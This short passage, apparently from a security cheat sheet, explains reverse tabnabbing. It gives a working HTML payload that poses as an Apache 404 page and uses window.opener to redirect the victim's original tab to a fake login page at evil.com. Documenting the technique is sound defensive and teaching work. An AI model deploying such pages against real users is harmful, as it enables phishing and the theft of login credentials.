## Redirecting to a fake 404 page

The new tab displays a 404 page which increases the likelihood that the victim will return to the previous tab. While the victim visits the page containing the code below, the initial tab will be redirected to https://evil.com/login.html.

```html
<!DOCTYPE html>
<html>
<head>
    <title>404 Not Found</title>
</head>
<body>
    <h1>Not Found</h1>
    <p>The requested URL was not found on this server.</p>
    <hr>
    <address>Apache/2.2.15 (Red Hat) Server at example.com Port 443</address>
    <script>
    	// Redirect the user to a fake login page
        window.opener.location.assign('https://evil.com/login.html');
    </script>
</body>
</html>
```